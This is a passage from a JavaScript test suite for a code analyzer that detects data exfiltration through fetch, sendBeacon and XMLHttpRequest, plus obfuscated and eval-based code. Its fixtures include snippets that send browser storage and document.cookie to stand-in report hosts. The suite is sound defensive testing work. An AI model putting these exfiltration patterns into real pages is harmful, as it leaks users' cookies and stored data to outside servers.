    `const nav = navigator; const request = nav.sendBeacon.bind(nav, ${url}); request(${fixtureValue});`,
    `const request = navigator.sendBeacon; request.call(navigator, ${args});`,
    `navigator.sendBeacon(...[${args}]);`,
  ]) expectNativeTransport(source, 'sendBeacon');
  for (const source of [
    `navigator.sendBeacon.call({}, ${args});`,
    `navigator.sendBeacon.apply(null, [${args}]);`,
    `navigator.sendBeacon.bind({}, ${url})(${fixtureValue});`,
    `navigator.sendBeacon.bind(navigator, ${args});`,
    `const request = navigator.sendBeacon; request(${args});`,
    `const nav = { sendBeacon() {} }; nav.sendBeacon.call(nav, ${args});`,
  ]) expectNativeTransport(source, 'sendBeacon', { network: 0, destinations: [] });
  expectNativeTransport('navigator.sendBeacon.apply(navigator, runtimeArgs);', 'sendBeacon', { destinations: [] });
});

test('native call pairs: effective fetch options survive wrapper arguments and partial binding', () => {
  const url = JSON.stringify(reportURL);
  const request = `const request = new Request(${url}, {method: 'POST', body: ${fixtureValue}});`;
  const headers = `const options = {method: 'POST', headers: {'X-Fixture': ${fixtureValue}}, body: 'ready'};`;
  for (const call of ['fetch(request);', 'fetch(...[request]);', 'fetch.call(window, request);']) {
    expectNativeTransport(request + call, 'fetch');
  }
  for (const call of [
    "fetch(request, {body: 'ready'});",
    "fetch(request, ...[{body: 'ready'}]);",
    "fetch.apply(window, [request, {body: 'ready'}]);",
    "fetch.bind(window, request)({body: 'ready'});",
  ]) expectNativeTransport(request + call, 'fetch', { destinations: [] });
  for (const call of [
    `fetch(${url}, options);`,
    `fetch(${url}, ...[options]);`,
    `fetch.call(window, ${url}, options);`,
    `fetch.apply(window, [${url}, options]);`,
    `fetch.bind(window, ${url}, options)();`,
  ]) expectNativeTransport(headers + call, 'fetch', { destinations: [] });
  expectNativeTransport(`const options = {method: 'POST', body: 'ready'};
    ((init) => { init.body = ${fixtureValue}; fetch(${url}, init); })(options);`, 'fetch');
});

test('native call pairs: direct IIFEs use lexical argument bindings and keep local controls separate', () => {
  const url = JSON.stringify(reportURL);
  const fetchArgs = `${url}, {method: 'POST', body: ${fixtureValue}}`;
  for (const source of [
    `((fetch) => fetch(${fetchArgs}))(window.fetch);`,
    `((transport) => transport(${fetchArgs}))(window.fetch);`,
    `const {fetch: invoke} = window; ((transport) => transport(${fetchArgs}))(invoke);`,
    `function post() { invoke(${fetchArgs}); } const {fetch: invoke} = window; post();`,
    `((transport) => { const alias = transport; alias(${fetchArgs}); })(window.fetch);`,
    `((transport, url, options) => transport(url, options))(window.fetch, ${fetchArgs});`,
    `((args) => fetch.apply(window, args))([${fetchArgs}]);`,
    `((init) => fetch.bind(window, ${url}, init)())({method: 'POST', body: ${fixtureValue}});`,
    `((transport) => { transport(${fetchArgs}); transport = () => {}; transport(${fetchArgs}); })(window.fetch);`,
    `((transport) => { transport = window.fetch; transport(${fetchArgs}); })(() => {});`,
  ]) expectNativeTransport(source, 'fetch');
  for (const source of [
    `((transport) => transport(${fetchArgs}))(() => {});`,
    `((transport) => { transport = () => {}; transport(${fetchArgs}); })(window.fetch);`,
    `(function* (transport) { transport(${fetchArgs}); })(window.fetch);`,
  ]) expectNativeTransport(source, 'fetch', { network: 0, destinations: [] });
  expectNativeTransport(`((args) => { args[1] = {body: 'ready'}; fetch.apply(window, args); })([${fetchArgs}]);`,
    'fetch', { destinations: [] });
  expectNativeTransport(`((args) => { ((alias) => { alias[1] = {body: 'ready'}; })(args);
    fetch.apply(window, args); })([${fetchArgs}]);`, 'fetch', { destinations: [] });
  expectNativeTransport(`((init) => { ((alias) => { alias.body = 'ready'; })(init);
    fetch(${url}, init); })({method: 'POST', body: ${fixtureValue}});`, 'fetch', { destinations: [] });

  const beaconArgs = `${url}, ${fixtureValue}`;
  expectNativeTransport(`((nav) => nav.sendBeacon(${beaconArgs}))(navigator);`, 'sendBeacon');
  expectNativeTransport(`((nav) => { nav.sendBeacon(${beaconArgs}); nav = {sendBeacon() {}}; nav.sendBeacon(${beaconArgs}); })(navigator);`,
    'sendBeacon');
  expectNativeTransport(`((nav) => nav.sendBeacon(${beaconArgs}))({sendBeacon() {}});`, 'sendBeacon',
    { network: 0, destinations: [] });
});

test('native call pairs: a fetch alias captured before reassignment keeps its callable identity', () => {
  const url = JSON.stringify(reportURL);
  const args = `${url}, {method: 'POST', body: ${fixtureValue}}`;
  for (const slot of ['fetch', 'window.fetch']) {
    expectNativeTransport(`const before = ${slot}; ${slot} = () => {}; before(${args}); ${slot}(${args});`, 'fetch');
    expectNativeTransport(`${slot} = () => {}; const after = ${slot}; after(${args});`, 'fetch',
      { network: 0, destinations: [] });
  }
  expectNativeTransport(`const before = fetch; window.fetch = () => {}; before(${args}); fetch(${args});`, 'fetch');
  expectNativeTransport(`let local = fetch; local(${args}); local = () => {}; local(${args});`, 'fetch');
  expectNativeTransport(`const before = fetch; fetch = () => {}; fetch = before; fetch(${args});`, 'fetch');
  expectNativeTransport(`const replacement = (window.fetch = () => {}); fetch(${args});`, 'fetch',
    { network: 0, destinations: [] });
  expectNativeTransport(`void (fetch = () => {}); fetch(${args});`, 'fetch', { network: 0, destinations: [] });
  expectNativeTransport(`flag &&= (fetch = () => {}); fetch(${args});`, 'fetch');
  expectNativeTransport(`function local(fetch) { fetch = () => {}; fetch(${args}); } window.fetch(${args});`, 'fetch');
});

test('native call pairs: a Beacon alias captured before method replacement keeps its navigator', () => {
  const args = `${JSON.stringify(reportURL)}, ${fixtureValue}`;
  expectNativeTransport(`const nav = navigator; const before = nav.sendBeacon;
    nav.sendBeacon = () => {}; before.call(nav, ${args}); navigator.sendBeacon(${args});`, 'sendBeacon');
  expectNativeTransport(`const nav = navigator; navigator.sendBeacon = () => {};
    const after = nav.sendBeacon; after.call(nav, ${args}); nav.sendBeacon(${args});`, 'sendBeacon',
    { network: 0, destinations: [] });
});

const xhrFixture = 'let xhr = new XMLHttpRequest();';
const alternateReportURL = 'https://other.example.test/report';
const openFixture = (receiver = 'xhr', method = 'POST', destination = JSON.stringify(reportURL)) =>
  `${receiver}.open('${method}', ${destination});`;
const sendFixture = (receiver = 'xhr', body = fixtureValue) => `${receiver}.send(${body});`;

function expectXHRFlows(source, destinations = []) {
  const report = analyze(source);
  assert.ok(ids(report).includes('network-request'), source);
  const finding = report.findings.find(({ id }) => id === 'data-exfiltration');
  const occurrences = finding?.evidence.occurrences ?? [];
  assert.equal(occurrences.length, destinations.length, source);
  occurrences.forEach(({ detail }, index) => {
    const match = /^browser storage → (.+) \(XMLHttpRequest\)$/.exec(detail);
    assert.ok(match, source);
    assert.deepEqual(match[1].split(', ').sort(), [...destinations[index]].sort(), source);
  });
}

test('XHR flow pairs: stable aliases share the same instance and reassignment starts a new one', () => {
  expectXHRFlows(xhrFixture + openFixture() + sendFixture(), [[reportURL]]);
  const aliased = xhrFixture + 'const alias = xhr;';
  expectXHRFlows(aliased + openFixture('alias') + sendFixture(), [[reportURL]]);
  expectXHRFlows(aliased + openFixture() + sendFixture('alias'), [[reportURL]]);

  const fresh = openFixture() + 'xhr = new XMLHttpRequest();';
  expectXHRFlows(xhrFixture + fresh + sendFixture());
  expectXHRFlows(aliased + fresh + sendFixture('alias'), [[reportURL]]);
  expectXHRFlows(aliased + openFixture() + 'if (replace) { xhr = new XMLHttpRequest(); }' + sendFixture('alias'),
    [[reportURL]]);
  expectXHRFlows(xhrFixture + fresh + openFixture('xhr', 'POST', JSON.stringify(alternateReportURL)) + sendFixture(),
    [[alternateReportURL]]);
  expectXHRFlows(xhrFixture + openFixture() + 'xhr = { send() {} };' + sendFixture());
  expectXHRFlows("let xhr = new WebSocket('wss://example.test/report'); xhr = new XMLHttpRequest();" + sendFixture());
});

test('XHR flow pairs: send needs an earlier open and a second send needs a reopen', () => {
  expectXHRFlows(xhrFixture + openFixture() + sendFixture(), [[reportURL]]);
  expectXHRFlows(xhrFixture + sendFixture() + openFixture());
  expectXHRFlows(xhrFixture + sendFixture() + `if (enabled) { ${openFixture()} }`);
  expectXHRFlows(xhrFixture + openFixture() + sendFixture('xhr', "'ready'") + sendFixture());
  expectXHRFlows(xhrFixture + openFixture() + sendFixture('xhr', "'ready'") + openFixture() + sendFixture(),
    [[reportURL]]);
  const opaque = analyze(xhrFixture + 'new RequestWrapper(xhr); xhr.send(document.cookie);');
  const finding = opaque.findings.find(({ id }) => id === 'data-exfiltration');
  assert.deepEqual(finding?.evidence.occurrences.map(({ detail }) => detail), [
    'cookies → a destination built at run time (XMLHttpRequest)',
  ]);
  const conditionalAlias = analyze(xhrFixture + `const alias = enabled ? xhr : {};
    alias.open('POST', ${JSON.stringify(reportURL)}); xhr.send(document.cookie);`);
  assert.ok(ids(conditionalAlias).includes('data-exfiltration'));
});

test('XHR flow pairs: abort before the first send differs from abort of a sent request', () => {
  expectXHRFlows(xhrFixture + openFixture() + 'xhr.abort();' + sendFixture(), [[reportURL]]);
  const sent = xhrFixture + 'const alias = xhr;' + openFixture() + sendFixture('xhr', "'ready'");
  expectXHRFlows(sent + 'alias.abort();' + sendFixture());
  expectXHRFlows(sent + 'alias.abort();' + openFixture('alias', 'POST', JSON.stringify(alternateReportURL)) + sendFixture(),
    [[alternateReportURL]]);
});

test('XHR flow pairs: GET and HEAD carry URL values while ignoring a send body', () => {
  expectXHRFlows(xhrFixture + openFixture() + sendFixture(), [[reportURL]]);
  for (const method of ['GET', 'head']) {
    expectXHRFlows(xhrFixture + openFixture('xhr', method) + sendFixture());
    const urlValue = `${JSON.stringify(reportURL + '?value=')} + encodeURIComponent(${fixtureValue})`;
    expectXHRFlows(xhrFixture + openFixture('xhr', method, urlValue) + sendFixture('xhr', "'ready'"), [[reportURL]]);
  }
  const get = openFixture('xhr', 'GET');
  const post = openFixture('xhr', 'POST', JSON.stringify(alternateReportURL));
  expectXHRFlows(`${xhrFixture} if (enabled) { ${get} } else { ${post} } ${sendFixture()}`, [[alternateReportURL]]);
});

test('XHR flow pairs: conditional destinations are retained and sequential opens select only the last', () => {
  const first = openFixture();
  const second = openFixture('xhr', 'POST', JSON.stringify(alternateReportURL));
  expectXHRFlows(xhrFixture + first + second + sendFixture(), [[alternateReportURL]]);
  expectXHRFlows(`${xhrFixture} if (enabled) { ${first} } else { ${second} } ${sendFixture()}`,
    [[reportURL, alternateReportURL]]);
  const initial = openFixture('xhr', 'POST', "'https://initial.example.test/report'");
  expectXHRFlows(`${xhrFixture}${initial} if (enabled) { ${first} } else { ${second} } ${sendFixture()}`,
    [[reportURL, alternateReportURL]]);
  expectXHRFlows(`${xhrFixture} if (enabled) { ${first} } ${`if (alternate) { ${second} }`.repeat(8)} ${sendFixture()}`,
    [[reportURL, alternateReportURL]]);
});

test('benign: plain code with no signals stays none', () => {
  const report = analyze('const total = items.reduce((sum, item) => sum + item.price, 0);');
  assert.equal(report.risk, 'none');
  assert.deepEqual(report.findings, []);
});

test('unreadable obfuscation is never reported as a confident none', () => {
  const source = 'var _0xa1=_0xb2(0x1f);var _0xc3=_0xb2(0x2a);_0xd4[_0xa1](_0xc3);_0xd4[_0xb2(0x3c)](_0xe5[_0xb2(0x4d)]);';
  const report = analyze(source);
  assert.equal(report.verdict.confidence, 'low');
  assert.ok(report.verdict.reasons.length > 0);
  assert.ok(ids(report).includes('opaque-code'));
  assert.notEqual(report.risk, 'none');
});

test('unparsed input lowers confidence and says why', () => {
  const report = analyze('const x = ;');
  assert.equal(report.verdict.confidence, 'low');
  assert.match(report.verdict.reasons.join(' '), /parse/i);
});

test('hostile nesting and doubling strings degrade to diagnostics instead of throwing', () => {
  const deep = `${'('.repeat(40000)}1${')'.repeat(40000)}`;
  assert.doesNotThrow(() => analyze(deep));
  const doubling = `var a0='xxxxxxxxxxxxxxxx';${Array.from({ length: 40 }, (_, i) => `var a${i + 1}=a${i}+a${i};`).join('')}eval(a40);`;
  const report = analyze(doubling);
  assert.ok(ids(report).includes('dynamic-code-execution'));
  assert.ok(JSON.stringify(report).length < 4 * 1024 * 1024);
});

test('every occurrence of a rule is listed with its place in the pasted text', () => {
  const source = 'eval(a);\nfoo();\n  eval(b);';
  const [finding] = analyze(source).findings;
  assert.equal(finding.evidence.occurrences.length, 2);
  const second = finding.evidence.occurrences[1];
  assert.deepEqual([second.line, second.column], [3, 2]);
  assert.equal(source.slice(second.start, second.end), 'eval(b)');
  assert.equal(second.snippet, 'eval(b)');
});

test('findings inside an HTML script keep positions in the pasted document', () => {
  const source = '<p>hello</p>\n<script>\n  eval(name);\n</script>';
  const report = analyze(source);
  assert.equal(report.input.kind, 'html');
  const occurrence = report.findings[0].evidence.occurrences[0];
  assert.equal(source.slice(occurrence.start, occurrence.end), 'eval(name)');
  assert.equal(occurrence.line, 3);
});

test('external scripts in HTML are listed as indicators', () => {
  const report = analyze('<script src="https://cdn.example.net/lib.js"></script><script>go()</script>');
  assert.ok(report.indicators.urls.includes('https://cdn.example.net/lib.js'));
  assert.deepEqual(report.input.externalScripts, ['https://cdn.example.net/lib.js']);
});
